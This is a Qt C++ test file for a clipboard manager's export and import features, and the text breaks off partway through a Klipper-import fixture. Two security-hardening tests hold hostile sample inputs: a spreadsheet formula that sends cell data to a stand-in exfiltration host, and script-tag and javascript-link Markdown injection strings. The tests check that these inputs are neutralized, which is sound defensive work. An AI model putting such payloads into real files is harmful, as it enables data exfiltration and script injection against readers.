#include <QtTest>

#include "BookmarkManager.h"
#include "ExportImportManager.h"
#include "SnippetManager.h"
#include "StorageManager.h"

#include <QCryptographicHash>
#include <QDataStream>
#include <QDateTime>
#include <QDir>
#include <QElapsedTimer>
#include <QFile>
#include <QFileInfo>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QRandomGenerator>
#include <QSet>
#include <QSqlDatabase>
#include <QSqlError>
#include <QSqlQuery>
#include <QTemporaryDir>

#include <atomic>

class TestExportImport : public QObject
{
    Q_OBJECT

private slots:
    void initTestCase();
    void init();
    void exportImportRoundTrip();
    void mergeKeepsNewerTimestamp();
    void blockedMergeAbortsImportAndRollsBack();
    void blockedUseCountRestoreAbortsImportAndRollsBack();
    void overwriteReplacesEverything();
    void skipDuplicates();
    void pinnedOnlyExport();
    void groupSubtreePreservesHierarchy();
    void roundTripsOcrTagsSnippetsAndSearches();
    void overwriteClearsAllUserData();
    void importBatchesSignalsIntoOneReset();
    void rejectsMalformedImportFiles();
    void olderVersionExportStillImports();
    void reportsExportWriteErrors();
    void writesAndPrunesAutomaticBackups();
    void importsKlipperHistory();
    void exportsReadingFormats();
    void csvExportNeutralizesFormulas();
    void markdownExportNeutralizesMetadata();
    void jsonImportReflagsUnflaggedSecrets();
    void klipperImportRefusesOversizedFiles();
    void exportsImagesForSelectionScope();
    void exportsImagesForFilterScope();
    void exportsImagesForPinnedAndGroupSubtree();
    void skipsEntriesWithoutStoredBlob();
    void excludesSensitiveImagesByDefault();
    void includesSensitiveImagesWhenOptedIn();
    void excludesSensitiveEntriesByDefault();
    void includesSensitiveEntriesWhenOptedIn();
    void neverOverwritesAndUsesCollisionSafeNames();
    void cancelLeavesNoManifest();
    void manifestOmitsPayloadTextUnlessOptedIn();
    void reportsUnwritableImageTarget();
    void exportsImagesAsJpegThroughEncoderHook();
    void reportsEncoderFailuresWithoutManifest();
    void requiresEncoderForJpegFormat();
    void exportJsonReportsProgressToTotal();
    void exportJsonCancelBeforeStartWritesNothing();
    void exportJsonCancelMidRunWritesNothing();
    void importCancelBeforeStartImportsNothing();
    void importCancelMidRunRollsBack();
    void importReportsProgressToTotal();
    void klipperCancelBeforeStartImportsNothing();
    void backupCancelBeforeStartWritesNothing();
    void freshExportDeclaresFormatV2();
    void rejectsSchemaVariants();
    void unknownTypeTagFallsBackToText();
    void corruptBlobAndNonNumericFields();
    void clampsOutOfRangeNumbers();
    void importChargesStoredPayloadNotDeclaredSize();
    void overwriteRejectsEntryWithoutHashAndKeepsData();
    void overwritePurgesPreviousTrash();
    void v1RichExportStillImports();
    void mergeTakesMaxOfFlagsAndCounts();
    void duplicateSnippetNameLeftUntouched();
    void intraFileDuplicatesSkippedInOverwrite();
    void danglingMembershipsIgnored();
    void badSavedSearchFilterStillImports();
    void staticHelpersReportKnownIds();
    void backupPruningEdgeCases();
    void backupListingIncludesZipAndBundleDirectories();
    void exportPathEdgeCases();
    void klipperTimestampFallbackAndBlankSkip();
    void klipperClampsOutOfRangeTimestamps();
    void imageExportSanitizesImportedHash();
    void importsCopyQUnencryptedTabs();
    void copyQMergeDedupsByContentHash();
    void copyQCancelRollsBack();
    void copyQRefusesEncryptedAndCorrupt();
    void copyQRefusesDecompressionBomb();
    void copyQRejectsOversizedDeclaredLengths();
    void copyQTenThousandEntriesWithinBudget();
    void importInnerWriteFailureRollsBackWholeBatchAndOverwrite();
    void klipperFlagsSecretsAndDedupKeepsSensitive();
    void copyQRejectsDeeplyNestedMetadataSafely();
    void copyQBoundsLyingSmallHeaderInflationAndSkipsNonRetained();
    void groupImportBoundedDepthAndSlashSafeNames();
    void jsonImportCountsSkippedMissingHash();
    void exportImagesWritesOwnerOnlyManifestAndFolder();
    void cleanupTestCase();

private:
    void seed(StorageManager *storage, BookmarkManager *bookmarks);
    // One stored image; returns the row id. The blob is opaque bytes — the
    // exporter writes them verbatim, so fixtures need no real PNG codec.
    qint64 seedImage(StorageManager *storage, const QByteArray &hash, const QByteArray &blob,
                     qint64 timestamp, const QString &app = QStringLiteral("camera"),
                     bool pinned = false, bool sensitive = false,
                     const QString &text = QString());
    QJsonObject readImageManifest(const QString &manifestPath);

    QTemporaryDir m_dir;
    StorageManager *m_storage = nullptr;
    BookmarkManager *m_bookmarks = nullptr;
    SnippetManager *m_snippets = nullptr;
    ExportImportManager *m_io = nullptr;
};

void TestExportImport::initTestCase()
{
}

void TestExportImport::init()
{
    delete m_io;
    delete m_bookmarks;
    delete m_snippets;
    delete m_storage; // deleteLater() never runs without an event loop
    m_storage = new StorageManager(m_dir.filePath(
        QStringLiteral("history-%1.db").arg(QRandomGenerator::global()->generate64())));
    m_bookmarks = new BookmarkManager(m_storage->database(), this);
    m_snippets = new SnippetManager(m_storage->database(), this);
    m_io = new ExportImportManager(m_storage, m_bookmarks, m_snippets, this);
}

void TestExportImport::cleanupTestCase()
{
    delete m_io;
    delete m_bookmarks;
    delete m_snippets;
    delete m_storage; // final fixture; without this LSAN flags it at exit
    m_io = nullptr;
    m_bookmarks = nullptr;
    m_snippets = nullptr;
    m_storage = nullptr;
}

void TestExportImport::seed(StorageManager *storage, BookmarkManager *bookmarks)
{
    for (int i = 0; i < 3; ++i) {
        ClipboardRecord record;
        record.hash = QByteArrayLiteral("hash-") + QByteArray::number(i);
        record.type = ContentType::Text;
        record.textData = QStringLiteral("payload %1").arg(i);
        record.preview = record.textData;
        record.timestamp = 1000 + i;
        record.sizeBytes = record.textData.size();
        record.sourceApp = QStringLiteral("seeder");
        storage->insertOrUpdate(record);
    }
    const qint64 group = bookmarks->createGroup(QStringLiteral("Imported"), 0,
                                                QStringLiteral("#3daee9"), QStringLiteral("folder"));
    bookmarks->assignEntry(1, group);
}

void TestExportImport::exportImportRoundTrip()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("export.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = path;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));
    QVERIFY(QFile::exists(path));

    // Fresh database, then import.
    init();
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 3);
    QCOMPARE(result.groupsImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(3));

    // Entries are exported newest-first; look the row up by hash, not by id.
    ClipboardRecord full;
    const auto rows = m_storage->fetchAll(FilterSpec{});
    for (const ClipboardRecord &row : rows) {
        if (row.hash == QByteArrayLiteral("hash-0")) {
            QVERIFY(m_storage->fetchFull(row.id, &full));
            break;
        }
    }
    QCOMPARE(full.textData, QStringLiteral("payload 0"));
    QCOMPARE(m_storage->sourceApps(), QStringList{QStringLiteral("seeder")});

    // The imported group exists with the same name and membership.
    const auto groups = m_bookmarks->groups();
    QCOMPARE(groups.size(), 1);
    QCOMPARE(groups.first().name, QStringLiteral("Imported"));
    QCOMPARE(m_bookmarks->entryCount(groups.first().id), 1);
}

void TestExportImport::mergeKeepsNewerTimestamp()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("export2.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    request.scope = ExportImportManager::Scope::Everything;
    QString error;
    QVERIFY(m_io->exportToFile(request, &error));

    // Make the local copy of entry #0 newer.
    m_storage->clearHistory(true);
    for (int i = 0; i < 3; ++i) {
        ClipboardRecord record;
        record.hash = QByteArrayLiteral("hash-") + QByteArray::number(i);
        record.type = ContentType::Text;
        record.textData = QStringLiteral("payload %1").arg(i);
        record.preview = record.textData;
        record.timestamp = i == 0 ? 99999 : 1000 + i;
        record.sizeBytes = record.textData.size();
        m_storage->insertOrUpdate(record);
    }

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesMerged, 3);
    QCOMPARE(m_storage->stats().entryCount, qint64(3)); // no duplicates

    // Look the row up by hash: ids are not stable across clears (AUTOINCREMENT).
    ClipboardRecord full;
    const auto rows = m_storage->fetchAll(FilterSpec{});
    for (const ClipboardRecord &row : rows) {
        if (row.hash == QByteArrayLiteral("hash-0")) {
            QVERIFY(m_storage->fetchFull(row.id, &full));
            break;
        }
    }
    QCOMPARE(full.timestamp, qint64(99999)); // local newer copy wins
}

void TestExportImport::blockedMergeAbortsImportAndRollsBack()
{
    seed(m_storage, m_bookmarks);

    // A database that rejects updates (a leftover trigger, a locked or
    // altered schema) must fail the import instead of reporting three
    // successful merges that never happened.
    QSqlQuery guard(m_storage->database());
    QVERIFY2(guard.exec("CREATE TRIGGER trg_test_block_update BEFORE UPDATE ON entries "
                       "BEGIN SELECT RAISE(ABORT, 'merge blocked by test'); END;"),
             qPrintable(guard.lastError().text()));

    const QString path = m_dir.filePath(QStringLiteral("blocked-merge.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,"entries":[
            {"hash":"hash-0","pinned":true,"useCount":77},
            {"hash":"hash-1","pinned":true,"useCount":77},
            {"hash":"hash-2","pinned":true,"useCount":77}
        ]})") > 0);
    }

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(!result.ok, qPrintable(result.error));
    QVERIFY(!result.error.isEmpty());
    QCOMPARE(m_storage->stats().entryCount, qint64(3));

    // Nothing merged, nothing partially applied: hash-0 is still the local
    // row with its original flags.
    ClipboardRecord full;
    for (const ClipboardRecord &row : m_storage->fetchAll(FilterSpec{})) {
        if (row.hash == QByteArrayLiteral("hash-0")) {
            QVERIFY(m_storage->fetchFull(row.id, &full));
            QVERIFY(!full.pinned);
            QCOMPARE(full.useCount, qint64(0));
        }
    }
}

void TestExportImport::blockedUseCountRestoreAbortsImportAndRollsBack()
{
    seed(m_storage, m_bookmarks);

    QSqlQuery guard(m_storage->database());
    QVERIFY2(guard.exec("CREATE TRIGGER trg_test_block_update BEFORE UPDATE ON entries "
                       "BEGIN SELECT RAISE(ABORT, 'use count blocked by test'); END;"),
             qPrintable(guard.lastError().text()));

    const QString path = m_dir.filePath(QStringLiteral("blocked-usecount.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,"entries":[
            {"hash":"brand-new","timestamp":5000,"type":"text",
             "text":"brand new","useCount":42}
        ]})") > 0);
    }

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(!result.ok, qPrintable(result.error));
    // The insert and its use-count restore roll back as one unit.
    QCOMPARE(m_storage->stats().entryCount, qint64(3));
}
void TestExportImport::overwriteReplacesEverything()
{
    seed(m_storage, m_bookmarks);

    // Export the 3 seeded entries first...
    const QString path = m_dir.filePath(QStringLiteral("export3.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    request.scope = ExportImportManager::Scope::Everything;
    QString error;
    QVERIFY(m_io->exportToFile(request, &error));

    // ...then add a local-only entry that Overwrite must wipe.
    ClipboardRecord extra;
    extra.hash = QByteArrayLiteral("local-only");
    extra.type = ContentType::Text;
    extra.textData = QStringLiteral("local");
    extra.preview = extra.textData;
    extra.timestamp = 42;
    m_storage->insertOrUpdate(extra);
    QCOMPARE(m_storage->stats().entryCount, qint64(4));

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(m_storage->stats().entryCount, qint64(3)); // local-only entry gone
}

void TestExportImport::skipDuplicates()
{
    seed(m_storage, m_bookmarks);
    const QString path = m_dir.filePath(QStringLiteral("skip.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    QVERIFY(m_io->exportToFile(request));

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::SkipDuplicates);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 0);
    QCOMPARE(result.entriesSkipped, 3);
    QCOMPARE(m_storage->stats().entryCount, qint64(3));
}

void TestExportImport::pinnedOnlyExport()
{
    seed(m_storage, m_bookmarks);
    ClipboardRecord first;
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QVERIFY(!rows.isEmpty());
    QVERIFY(m_storage->fetchFull(rows.last().id, &first));
    QVERIFY(m_storage->setPinned(first.id, true));

    const QString path = m_dir.filePath(QStringLiteral("pinned.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::PinnedOnly;
    request.path = path;
    QVERIFY(m_io->exportToFile(request));

    init();
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    ClipboardRecord imported;
    const auto importedRows = m_storage->fetchAll(FilterSpec{});
    QVERIFY(m_storage->fetchFull(importedRows.first().id, &imported));
    QVERIFY(imported.pinned);
}

void TestExportImport::groupSubtreePreservesHierarchy()
{
    ClipboardRecord record;
    record.hash = QByteArrayLiteral("subtree-entry");
    record.type = ContentType::Text;
    record.textData = QStringLiteral("subtree payload");
    record.preview = record.textData;
    record.timestamp = 1000;
    const qint64 entryId = m_storage->insertOrUpdate(record);

    // Names intentionally sort child before parent to exercise import ordering.
    const qint64 root = m_bookmarks->createGroup(QStringLiteral("Zebra"));
    const qint64 child = m_bookmarks->createGroup(QStringLiteral("Alpha"), root);
    const qint64 outside = m_bookmarks->createGroup(QStringLiteral("Outside"));
    QVERIFY(m_bookmarks->assignEntry(entryId, child));
    QVERIFY(outside > 0);

    const QString path = m_dir.filePath(QStringLiteral("subtree.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::GroupSubtree;
    request.groupId = root;
    request.path = path;
    QVERIFY(m_io->exportToFile(request));

    init();
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);

    const auto groups = m_bookmarks->groups();
    QCOMPARE(groups.size(), 2);
    std::optional<BookmarkGroup> importedRoot;
    std::optional<BookmarkGroup> importedChild;
    for (const BookmarkGroup &group : groups) {
        if (group.name == QStringLiteral("Zebra"))
            importedRoot = group;
        if (group.name == QStringLiteral("Alpha"))
            importedChild = group;
    }
    QVERIFY(importedRoot.has_value());
    QVERIFY(importedChild.has_value());
    QCOMPARE(importedRoot->parentId, qint64(0));
    QCOMPARE(importedChild->parentId, importedRoot->id);
    QCOMPARE(m_bookmarks->entryCount(importedChild->id), 1);
}

void TestExportImport::roundTripsOcrTagsSnippetsAndSearches()
{
    ClipboardRecord image;
    image.hash = QByteArrayLiteral("rt-image");
    image.type = ContentType::Image;
    image.blobData = QByteArrayLiteral("PNGDATA");
    image.hasBlob = true;
    image.preview = QStringLiteral("Image 4x4");
    image.timestamp = 1000;
    const qint64 imageId = m_storage->insertOrUpdate(image);
    QVERIFY(imageId > 0);
    QVERIFY(m_storage->setOcrText(imageId, QStringLiteral("recognized words")));
    QVERIFY(m_storage->addTag(imageId, QStringLiteral("work")));
    QVERIFY(m_storage->addTag(imageId, QStringLiteral("screenshots")));

    QVERIFY(m_snippets->createSnippet(QStringLiteral("Signature"),
                                      QStringLiteral("Best, {{clipboard}}"),
                                      QStringLiteral("Meta+Shift+1")) > 0);

    FilterSpec saved;
    saved.searchText = QStringLiteral("invoice");
    saved.sourceApp = QStringLiteral("kate");
    QVERIFY(m_storage->addSavedSearch(QStringLiteral("Invoices"), saved) > 0);

    const QString path = m_dir.filePath(QStringLiteral("v2.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    request.scope = ExportImportManager::Scope::Everything;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));

    init();
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(result.tagsImported, 2);
    QCOMPARE(result.snippetsImported, 1);
    QCOMPARE(result.savedSearchesImported, 1);

    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 1);
    ClipboardRecord full;
    QVERIFY(m_storage->fetchFull(rows.first().id, &full));
    QCOMPARE(full.ocrText, QStringLiteral("recognized words"));
    QCOMPARE(m_storage->tagsForEntry(rows.first().id),
             (QStringList{QStringLiteral("screenshots"), QStringLiteral("work")}));

    const auto snippets = m_snippets->snippets();
    QCOMPARE(snippets.size(), 1);
    QCOMPARE(snippets.first().name, QStringLiteral("Signature"));
    QCOMPARE(snippets.first().templateText, QStringLiteral("Best, {{clipboard}}"));
    QCOMPARE(snippets.first().shortcut, QStringLiteral("Meta+Shift+1"));

    const auto searches = m_storage->savedSearches();
    QCOMPARE(searches.size(), 1);
    QCOMPARE(searches.first().name, QStringLiteral("Invoices"));
    QCOMPARE(searches.first().filter.searchText, QStringLiteral("invoice"));
    QCOMPARE(searches.first().filter.sourceApp, QStringLiteral("kate"));
}

void TestExportImport::overwriteClearsAllUserData()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("overwrite-all.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    QVERIFY(m_io->exportToFile(request));

    // Local-only data of every kind must not survive an Overwrite import.
    ClipboardRecord extra;
    extra.hash = QByteArrayLiteral("local-only");
    extra.type = ContentType::Text;
    extra.textData = QStringLiteral("local");
    extra.preview = extra.textData;
    QVERIFY(m_storage->insertOrUpdate(extra) > 0);
    const auto localRows = m_storage->fetchAll(FilterSpec{});
    QVERIFY(m_storage->addTag(localRows.first().id, QStringLiteral("local-tag")));
    QVERIFY(m_snippets->createSnippet(QStringLiteral("Local snippet"),
                                      QStringLiteral("local template")) > 0);
    QVERIFY(m_storage->addSavedSearch(QStringLiteral("Local search"), FilterSpec{}) > 0);

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(m_storage->stats().entryCount, qint64(3));
    QCOMPARE(m_storage->allTags(), QStringList());
    QVERIFY(m_snippets->snippets().isEmpty());
    QVERIFY(m_storage->savedSearches().isEmpty());
}

void TestExportImport::importBatchesSignalsIntoOneReset()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("batched.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    QVERIFY(m_io->exportToFile(request));

    init();
    QSignalSpy addedSpy(m_storage, &StorageManager::entryAdded);
    QSignalSpy touchedSpy(m_storage, &StorageManager::entryTouched);
    QSignalSpy resetSpy(m_storage, &StorageManager::storageReset);

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 3);

    // Bulk mode: the whole import is one transaction and one refresh instead
    // of a signal storm per row.
    QCOMPARE(addedSpy.count(), 0);
    QCOMPARE(touchedSpy.count(), 0);
    QCOMPARE(resetSpy.count(), 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(3));
    QCOMPARE(m_storage->savedSearches().size(), 0); // nothing pending from the bulk
}

void TestExportImport::exportsReadingFormats()
{
    // Delimiters, quotes and line breaks must survive every format.
    ClipboardRecord tricky;
    tricky.hash = QByteArrayLiteral("tricky");
    tricky.type = ContentType::Text;
    tricky.textData = QStringLiteral("line one\nline two, with \"quotes\"");
    tricky.preview = QStringLiteral("line one …");
    tricky.timestamp = 1000;
    tricky.sourceApp = QStringLiteral("kate");
    tricky.pinned = true;
    const qint64 trickyId = m_storage->insertOrUpdate(tricky);
    QVERIFY(trickyId > 0);
    QVERIFY(m_storage->addTag(trickyId, QStringLiteral("work")));

    ClipboardRecord markup;
    markup.hash = QByteArrayLiteral("markup");
    markup.type = ContentType::Text;
    markup.textData = QStringLiteral("<b>bold</b> & \"quoted\"");
    markup.preview = markup.textData;
    markup.timestamp = 2000;
    m_storage->insertOrUpdate(markup);

    ClipboardRecord fenced;
    fenced.hash = QByteArrayLiteral("fenced");
    fenced.type = ContentType::Text;
    fenced.textData = QStringLiteral("a ``` fenced block");
    fenced.preview = fenced.textData;
    fenced.timestamp = 3000;
    m_storage->insertOrUpdate(fenced);

    const auto exportAs = [this](ExportImportManager::ExportFormat format, const QString &name) {
        ExportImportManager::ExportRequest request;
        request.path = m_dir.filePath(name);
        request.format = format;
        QString error;
        if (!m_io->exportToFile(request, &error)) {
            qWarning("export failed: %s", qPrintable(error));
            return QString();
        }
        QFile file(request.path);
        if (!file.open(QIODevice::ReadOnly))
            return QString();
        return QString::fromUtf8(file.readAll());
    };

    // --- CSV: RFC 4180 quoting, tags joined with "; ", flags as 0/1 ----------
    const QString csv = exportAs(ExportImportManager::ExportFormat::Csv, QStringLiteral("h.csv"));
    QVERIFY(!csv.isEmpty());
    QVERIFY(csv.startsWith(QStringLiteral(
        "timestamp,type,source_app,source_window,pinned,sensitive,use_count,tags,text\n")));
    QVERIFY(csv.contains(QStringLiteral(",\"line one\nline two, with \"\"quotes\"\"\"\n")));
    QVERIFY(csv.contains(QStringLiteral(",work,")));
    QVERIFY(csv.contains(QStringLiteral(",\"<b>bold</b> & \"\"quoted\"\"\"\n")));
    QVERIFY(csv.contains(QStringLiteral(",kate,")));
    QVERIFY(csv.contains(QStringLiteral("a ``` fenced block")));

    // --- Markdown: heading per entry, fenced text, longer fence on demand ----
    const QString md = exportAs(ExportImportManager::ExportFormat::Markdown, QStringLiteral("h.md"));
    QVERIFY(!md.isEmpty());
    QVERIFY(md.startsWith(QStringLiteral("# Egoboard history")));
    QVERIFY(md.contains(QStringLiteral("· pinned")));
    QVERIFY(md.contains(QStringLiteral("Tags: work")));
    QVERIFY(md.contains(QStringLiteral("```\nline one\nline two, with \"quotes\"\n```")));
    QVERIFY(md.contains(QStringLiteral("````\na ``` fenced block\n````")));

    // --- HTML: escaped text, table rows ---------------------------------------
    const QString html = exportAs(ExportImportManager::ExportFormat::Html, QStringLiteral("h.html"));
    QVERIFY(!html.isEmpty());
    QVERIFY(html.startsWith(QStringLiteral("<!DOCTYPE html>")));
    QVERIFY(html.contains(QStringLiteral("&lt;b&gt;bold&lt;/b&gt; &amp; &quot;quoted&quot;")));
    QVERIFY(!html.contains(QStringLiteral("<b>bold</b>")));
    QVERIFY(html.contains(QStringLiteral("<td>kate (pinned)</td>")));
    QVERIFY(html.contains(QStringLiteral("<td>work</td>")));
    QVERIFY(html.endsWith(QStringLiteral("</html>\n")));

    // Every entry appears exactly once in each format.
    QCOMPARE(csv.count(QStringLiteral("plain entry")), 0); // none in this fixture
    QCOMPARE(csv.count(QStringLiteral("line one")), 1);
    QCOMPARE(md.count(QStringLiteral("## ")), 3);
    QCOMPARE(html.count(QStringLiteral("<tr><td>")), 3); // header row has <th> cells
}

void TestExportImport::csvExportNeutralizesFormulas()
{
    // CSV formula injection (security hardening): clipboard text can be
    // attacker-influenced, so a payload that would execute as a spreadsheet
    // formula when the export is opened must arrive neutralized instead.
    ClipboardRecord payload;
    payload.hash = QByteArrayLiteral("formula");
    payload.type = ContentType::Text;
    payload.textData = QStringLiteral("=WEBSERVICE(\"http://exfil.test/\"&A1)");
    payload.preview = payload.textData;
    payload.timestamp = 4000;
    QVERIFY(m_storage->insertOrUpdate(payload) > 0);

    ClipboardRecord numeric;
    numeric.hash = QByteArrayLiteral("numeric");
    numeric.type = ContentType::Text;
    numeric.textData = QStringLiteral("-5.2 and +7 stay untouched, +cmd does not");
    numeric.preview = numeric.textData;
    numeric.timestamp = 5000;
    QVERIFY(m_storage->insertOrUpdate(numeric) > 0);

    ExportImportManager::ExportRequest request;
    request.path = m_dir.filePath(QStringLiteral("formula.csv"));
    request.format = ExportImportManager::ExportFormat::Csv;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));
    QFile file(request.path);
    QVERIFY(file.open(QIODevice::ReadOnly));
    const QString csv = QString::fromUtf8(file.readAll());

    // The '=' payload cell is neutralized by a leading space...
    QVERIFY(csv.contains(QStringLiteral(" =WEBSERVICE")));
    QVERIFY(csv.contains(QStringLiteral(" +cmd")));
    // ...while regular numeric prefixes survive verbatim.
    QVERIFY(csv.contains(QStringLiteral("-5.2 and +7 stay untouched")));
    // No text cell may still open a formula anywhere.
    for (const QString &line : csv.split(QLatin1Char('\n'), Qt::SkipEmptyParts)) {
        const int textColumn = line.lastIndexOf(QLatin1Char(','));
        QVERIFY(textColumn > 0);
        const QString textCell = line.mid(textColumn + 1);
        QVERIFY(!textCell.startsWith(QLatin1Char('=')));
        QVERIFY(!textCell.startsWith(QLatin1Char('@')));
        QVERIFY(!textCell.startsWith(QLatin1Char('+')));
    }
}

void TestExportImport::markdownExportNeutralizesMetadata()
{
    // Markdown metadata injection (security hardening): source app, window
    // title and tags come from other applications; a hostile window title
    // must not inject headings, links or inline HTML into the rendered
    // export.
    ClipboardRecord hostile;
    hostile.hash = QByteArrayLiteral("md-metadata");
    hostile.type = ContentType::Text;
    hostile.textData = QStringLiteral("body stays fenced");
    hostile.preview = hostile.textData;
    hostile.timestamp = 6000;
    hostile.sourceApp = QStringLiteral("app *with* markers");
    hostile.sourceWindow = QStringLiteral("Invoice\n\n<script>alert(1)</script> [x](javascript:alert(2)) `code`");
    const qint64 id = m_storage->insertOrUpdate(hostile);
    QVERIFY(id > 0);
    QVERIFY(m_storage->addTag(id, QStringLiteral("tag<script>")));
    QVERIFY(m_storage->addTag(id, QStringLiteral("[link](javascript:x)")));

    ExportImportManager::ExportRequest request;
    request.path = m_dir.filePath(QStringLiteral("hostile.md"));
    request.format = ExportImportManager::ExportFormat::Markdown;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));
    QFile file(request.path);
    QVERIFY(file.open(QIODevice::ReadOnly));
    const QString md = QString::fromUtf8(file.readAll());

    // No raw HTML and no new markdown blocks from the window title.
    QVERIFY(!md.contains(QStringLiteral("<script>")));
    QVERIFY(!md.contains(QStringLiteral("<script>alert(1)</script>")));
    // The window title collapses to one line...
    QVERIFY(!md.contains(QStringLiteral("Window: Invoice\n")));
    // ...with HTML-escaped angle brackets and backslashed markdown syntax.
    QVERIFY(md.contains(QStringLiteral("&lt;script&gt;alert(1)&lt;/script&gt;")));
    QVERIFY(md.contains(QStringLiteral("\\[x\\](javascript:alert(2))")));
    QVERIFY(md.contains(QStringLiteral("app \\*with\\* markers")));
    QVERIFY(md.contains(QStringLiteral("tag&lt;script&gt;")));
    QVERIFY(md.contains(QStringLiteral("\\[link\\](javascript:x)")));
    // The fenced body itself is untouched.
    QVERIFY(md.contains(QStringLiteral("\n```\nbody stays fenced\n```\n")));
}

void TestExportImport::writesAndPrunesAutomaticBackups()
{
    seed(m_storage, m_bookmarks);
    const QString folder = m_dir.filePath(QStringLiteral("backups"));

    // Keeps everything when prune is disabled, and creates the folder itself.
    QStringList written;
    for (int i = 0; i < 3; ++i) {
        const auto result = m_io->writeBackup(folder, 0);
        QVERIFY2(result.ok, qPrintable(result.error));
        QVERIFY(QFile::exists(result.path));
        QVERIFY(result.path.contains(QStringLiteral("egoboard-backup-")));
        QCOMPARE(result.pruned, 0);
        written << result.path;
    }
    const QStringList names = ExportImportManager::listBackups(folder);
    QCOMPARE(names.size(), 3);
    QCOMPARE(names.first(), written.last()); // newest first

    // Pruning keeps the newest N and reports how many files it removed.
    QCOMPARE(ExportImportManager::pruneBackups(folder, 1), 2);
    const QStringList remaining = ExportImportManager::listBackups(folder);
    QCOMPARE(remaining.size(), 1);
    QCOMPARE(remaining.first(), written.last());
    QVERIFY(QFile::exists(remaining.first()));

    // The written file is a real export: importing it back into a fresh
    // database restores the entries.
    init();
    const auto imported = m_io->importFromFile(remaining.first(),
                                               ExportImportManager::ImportMode::Merge);
    QVERIFY2(imported.ok, qPrintable(imported.error));
    QCOMPARE(imported.entriesImported, 3);

    // An unwritable/empty configuration is reported instead of crashing.
    const auto noFolder = m_io->writeBackup(QString(), 3);
    QVERIFY(!noFolder.ok);
    QVERIFY(!noFolder.error.isEmpty());
}

void TestExportImport::importsKlipperHistory()
{
    // Build a database shaped like Klipper's history3.sqlite (KF6 schema).
    const QString klipperPath = m_dir.filePath(QStringLiteral("history3.sqlite"));
    const QString connectionName = QStringLiteral("klipper-fixture");
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connectionName);
        db.setDatabaseName(klipperPath);
        QVERIFY(db.open());
        QSqlQuery query(db);
        QVERIFY(query.exec(QStringLiteral(
            "CREATE TABLE main (uuid char(40) PRIMARY KEY, added_time REAL NOT NULL,"
            " last_used_time REAL, mimetypes TEXT NOT NULL, text NTEXT, starred BOOLEAN)")));
        QVERIFY(query.exec(QStringLiteral("CREATE TABLE version (db_version INT NOT NULL)")));
        QVERIFY(query.exec(QStringLiteral("INSERT INTO version (db_version) VALUES (3)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('a', 1500000000.5, 1500000100.0, 'text/plain', 'first klipper entry', 0)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('b', 1500000500.0, 1500000600.0, 'text/plain', 'starred klipper entry', 1)")));
        // Image items have no text and are skipped.
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
